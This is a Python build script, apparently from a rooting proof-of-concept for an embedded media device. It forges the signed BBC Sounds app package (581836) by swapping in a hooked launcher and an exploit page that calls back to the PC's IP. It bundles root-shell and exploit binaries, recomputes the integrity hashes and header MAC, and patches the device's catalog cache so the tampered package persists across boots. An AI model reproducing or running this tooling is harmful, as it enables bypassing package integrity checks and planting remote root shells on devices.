#!/usr/bin/env python3
"""Rebuild + forge the gated BBC Sounds (581836) package with the current PC IP.

    webview/tools/build_pkg.py [--ip A.B.C.D] [--device A.B.C.D]
                               [--out FILE] [--desc FILE]

After a hotspot renumber this regenerates everything that has a PC IP baked
in, in one step:

 1. resolve the PC IP: --ip > $POC_PC > config.jsonc pcIp > route-to-device
 2. render webview/public/sqbuild/poc.tpl.html -> html/poc.html
    (sd.html is copied verbatim; it has no IP) and install the gated
    wrapper main-hooked.brs as source/main.brs
 3. extract the payload squashfs from the stock package zip, unsquash it,
    overlay our pages, and mksquashfs it back (zstd, 128K, no xattrs,
    all-root - the same parameters the proven gated payload used)
 4. patch dev_hash in the TLV, rebuild the md5 Merkle tree and the header
    MAC (webview/tools/build_pak.py, shm key) and write the forged zip
 5. build the fallback desc seed (desc-orig.gz with the 581836 record's
    sha256/sz set to the forged zip) and print the device staging commands.
    On device, store setup.sh patches the live /nvram/desc_cache.json.gz on
    the fly (only the 581836 sha256/sz), so the seed is only used when that
    file is missing.
"""
import argparse
import gzip
import hashlib
import json
import os
import shutil
import struct
import subprocess
import sys
import tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)                       # webview/
REPO = os.path.dirname(ROOT)
SQ = os.path.join(ROOT, "public", "sqbuild")
sys.path.insert(0, os.path.join(ROOT, "tools"))
import devnet  # noqa: E402
from build_pak import build as pak_build  # noqa: E402

STOCK_ZIP = os.path.join(SQ, "581836-stock.zip")
POC_TPL = os.path.join(SQ, "poc.tpl.html")
SD_HTML = os.path.join(SQ, "sd.html")
MAIN_HOOKED = os.path.join(SQ, "main-hooked.brs")
PAYLOAD_DIR = os.path.join(ROOT, "payloads")
# PC-free payload: the launcher and everything it copies to /tmp/own.
PAYLOAD_FILES = [
    ("lib/busybox", os.path.join(PAYLOAD_DIR, "busybox")),
    ("lib/rshell", os.path.join(PAYLOAD_DIR, "rshell7.elf")),
    ("lib/mtbl", os.path.join(PAYLOAD_DIR, "mali_tbl_5566.elf")),
    ("lib/patch6", os.path.join(PAYLOAD_DIR, "patch6.elf")),
    ("lib/launcher", os.path.join(PAYLOAD_DIR, "launcher.elf")),
    ("lib/patchonly.sh", os.path.join(REPO, "appstore", "patchonly.sh")),
]
DESC_ORIG = os.path.join(SQ, "desc-orig.gz")
BS = 0x1000


def resolve_ip(args):
    ip = args.ip or os.environ.get("POC_PC") or ""
    if not devnet.valid_ip(ip):
        cfg = devnet.load_jsonc(os.environ.get("POC_CONFIG")
                                or os.path.join(REPO, "config.jsonc"))
        ip, _dev = devnet.resolve_pc(cfg, args.device or
                                     os.environ.get("DEVICE_IP", ""))
    if not devnet.valid_ip(ip):
        sys.exit("!! no PC IP (pass --ip A.B.C.D)")
    return ip


def arm_mov(imm16, is_movt):
    base = 0xE3400000 if is_movt else 0xE3000000
    return (base | ((imm16 >> 12) << 16) | (imm16 & 0xfff)) & 0xFFFFFFFF


def render_poc(ip, port):
    parts = [int(x) for x in ip.split(".")]
    lo = parts[0] | (parts[1] << 8)
    hi = parts[2] | (parts[3] << 8)
    word = ((parts[0] | (parts[1] << 8) | (parts[2] << 16) | (parts[3] << 24))
            & 0xFFFFFFFF)
    port_net = ((port >> 8) & 0xff) | ((port & 0xff) << 8)
    with open(POC_TPL) as f:
        page = f.read()
    for marker, value in (("__IP_WORD__", "%08x" % word),
                          ("__PORT_WORD__", "%08x" % (2 | (port_net << 16)))):
        if marker not in page:
            sys.exit("!! %s missing from %s" % (marker, POC_TPL))
        page = page.replace(marker, value)
    return page


def tlv_span(src):
    """(tlv_off, tlv_end) of the stock package's TLV block."""
    off = BS
    while True:
        off = src.find(b"\xff\xfe", off)
        if off < 0:
            sys.exit("!! no TLV found in stock package")
        if off % BS == 0:
            break
        off += 1
    o = off + 2
    while o < len(src) and src[o:o + 1] in (b"a", b"v"):
        t = src[o:o + 1]
        o += 1
        ln = struct.unpack("<H", src[o:o + 2])[0]
        o += 2 + ln
    return off, o


def extract_payload(src, tlv_off, tmp):
    """Unsquash the stock payload pages (1..tlv_off) into tmp/tree."""
    sqfs = os.path.join(tmp, "stock.sqfs")
    with open(sqfs, "wb") as f:
        f.write(src[BS:tlv_off])
    tree = os.path.join(tmp, "tree")
    subprocess.run(["unsquashfs", "-d", tree, "-f", "-no-progress",
                    "-no-xattrs", sqfs],
                   check=True, stdout=subprocess.DEVNULL)
    return tree


def build_sqfs(tree, out_sfs):
    # Fixed timestamps make the forged package reproducible: live_patch.py
    # compares the device's zip hash with this build to decide whether the
    # stock/catalog changed, so identical inputs must give an identical zip.
    subprocess.run(["mksquashfs", tree, out_sfs, "-comp", "zstd",
                    "-Xcompression-level", "19",
                    "-b", "131072", "-no-xattrs", "-all-root",
                    "-all-time", "1656097963", "-mkfs-time", "1656097963",
                    "-quiet", "-no-progress"], check=True)
    return os.path.getsize(out_sfs)


def patch_mtbl_local(src):
    """Point mtbl's root-shell callback at 127.0.0.1:5566 (port is baked)."""
    b = bytearray(src)
    # Current clang keeps the sockaddr constants in a literal pool:
    #   .word 0xbe150002 (AF_INET, port 5566), .word 0x0100000a (10.0.0.1)
    lit = struct.pack("<II", 0xbe150002, 0x0100000a)
    i = b.find(lit)
    if i >= 0:
        struct.pack_into("<I", b, i + 4, 0x0100007f)  # 127.0.0.1
        return bytes(b)
    # Older builds materialized the IP with movw/movt r0 at fixed offsets.
    if struct.unpack_from("<I", b, 0x1308)[0] == arm_mov(0x000a, False) and \
       struct.unpack_from("<I", b, 0x130c)[0] == arm_mov(0x0100, True):
        struct.pack_into("<I", b, 0x1308, arm_mov(0x007f, False))
        struct.pack_into("<I", b, 0x130c, arm_mov(0x0100, True))
        return bytes(b)
    sys.exit("!! mtbl root-shell address pattern not found")


def patch_dev_hash(src, tlv_off, tlv_end, payload, capacity):
    pad = payload + b"\x00" * (capacity - len(payload))
    dh = hashlib.md5(pad).hexdigest()
    blob = bytearray(src)
    i = blob.find(b"dev_hash", tlv_off, tlv_end)
    if i < 0:
        sys.exit("!! no dev_hash in TLV")
    i += len(b"dev_hash") + 3
    old = bytes(blob[i:i + 32]).decode()
    blob[i:i + 32] = dh.encode()
    print("dev_hash %s -> %s" % (old, dh))
    return bytes(blob)


def find_rec(obj):
    """Find the 581836 record whether the cache is a list or a dict.

    The record is {'app': {...}, 'l': ..., ...}; the package fields we patch
    (sha256/sz) live in the nested 'app' object.
    """
    vals = obj if isinstance(obj, list) else obj.values()
    for v in vals:
        if not isinstance(v, dict):
            continue
        if str(v.get("id")) == "581836":
            return v.get("app") if isinstance(v.get("app"), dict) else v
    return None


def patch_desc(new_sha, new_sz, out_desc):
    raw = gzip.open(DESC_ORIG, "rb").read().decode()
    target = find_rec(json.loads(raw))
    if target is None:
        sys.exit("!! 581836 record not found in %s" % DESC_ORIG)
    old_sha, old_sz = str(target.get("sha256")), str(target.get("sz"))
    if old_sha:
        raw = raw.replace('"%s"' % old_sha, '"%s"' % new_sha, 1)
    if old_sz:
        idx = raw.find('"sz" : "%s"' % old_sz)
        if idx >= 0:
            raw = (raw[:idx] + '"sz" : "%s"' % new_sz +
                   raw[idx + len('"sz" : "%s"' % old_sz):])
    got = find_rec(json.loads(raw))
    assert got and got.get("sha256") == new_sha and got.get("sz") == str(new_sz), \
        "desc patch did not stick"
    with open(out_desc, "wb") as f:
        f.write(gzip.compress(raw.encode()))
    print("desc: %s (sha256 %s.., sz %s)" %
          (out_desc, new_sha[:8], new_sz))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--ip", help="PC IP (default: autodetect)")
    ap.add_argument("--device", help="device IP hint for autodetect")
    ap.add_argument("--src", default=STOCK_ZIP)
    ap.add_argument("--out", default=os.path.join(SQ, "581836-gated.zip"))
    ap.add_argument("--desc", default=os.path.join(SQ, "desc-patched.gz"))
    args = ap.parse_args()

    ip = resolve_ip(args)
    cfg = devnet.load_jsonc(os.environ.get("POC_CONFIG")
                            or os.path.join(REPO, "config.jsonc"))
    port = int(((cfg.get("listeners") or {}).get("drop") or {}).get("port",
                                                                 4466))
    print("PC IP:", ip, "drop port:", port)

    page = render_poc(ip, port)
    with open(args.src, "rb") as f:
        src = f.read()
    tlv_off, tlv_end = tlv_span(src)
    capacity = tlv_off - BS

    with tempfile.TemporaryDirectory() as tmp:
        tree = extract_payload(src, tlv_off, tmp)
        poc_path = os.path.join(tree, "html", "poc.html")
        os.makedirs(os.path.dirname(poc_path), exist_ok=True)
        with open(poc_path, "w") as f:
            f.write(page)
        shutil.copyfile(SD_HTML, os.path.join(tree, "html", "sd.html"))
        # The gated wrapper (source/main.brs): serves the local poc.html when
        # persist:/poc_local is "1", stock behaviour otherwise. Without this
        # the webview always loads the network URL and the package is pointless.
        brs = os.path.join(tree, "source", "main.brs")
        if not os.path.exists(os.path.dirname(brs)):
            sys.exit("!! no source/ dir in stock payload; wrapper path wrong")
        shutil.copyfile(MAIN_HOOKED, brs)
        # PC-free payload: the launcher and everything it copies to /tmp/own.
        for rel, srcf in PAYLOAD_FILES:
            dst = os.path.join(tree, rel)
            os.makedirs(os.path.dirname(dst), exist_ok=True)
            if os.path.basename(srcf) == "mali_tbl_5566.elf":
                with open(dst, "wb") as f:
                    f.write(patch_mtbl_local(open(srcf, "rb").read()))
            else:
                shutil.copyfile(srcf, dst)
            os.chmod(dst, 0o755)
        # Qt fonts (1.8 MB) are only used by the stock BBC Sounds UI, which
        # this package never loads (local poc.html only); drop them so the
        # static busybox fits in the payload.
        qt = os.path.join(tree, "qt")
        if os.path.isdir(qt):
            shutil.rmtree(qt)
        # Channel icons/splash (40 KB of PNG, incompressible) go too; the
        # launcher never shows them and the manifest tolerates missing art.
        images = os.path.join(tree, "images")
        if os.path.isdir(images):
            shutil.rmtree(images)
        sfs = os.path.join(tmp, "payload.sfs")
        size = build_sqfs(tree, sfs)
        print("payload squashfs: %d bytes (capacity %d)" % (size, capacity))
        if size > capacity:
            sys.exit("!! payload does not fit")
        with open(sfs, "rb") as f:
            payload = f.read()

    src2 = patch_dev_hash(src, tlv_off, tlv_end, payload, capacity)
    out = pak_build(src2, payload)
    with open(args.out, "wb") as f:
        f.write(out)

    sha = hashlib.sha256(out).hexdigest()
    md5 = hashlib.md5(out).hexdigest()
    print("wrote %s (%d bytes)" % (args.out, len(out)))
    print("md5 %s" % md5)
    print("sha256 %s" % sha)

    patch_desc(sha, len(out), args.desc)

    print("""
device staging: appstore/deploy.sh ships this zip (+ desc-patched.gz as the
fallback seed) in the store bundle and as /tmp/own extras; patchonly.sh copies
the zip to /nvram/plugins/581836.zip and arms persist:/poc_local = "1".
store setup.sh then patches the device's live /nvram/desc_cache.json.gz on
the fly (only the 581836 record's sha256/sz) so the boot sync keeps it
(PC-free reroot after the next boot).""")


if __name__ == "__main__":
    main()
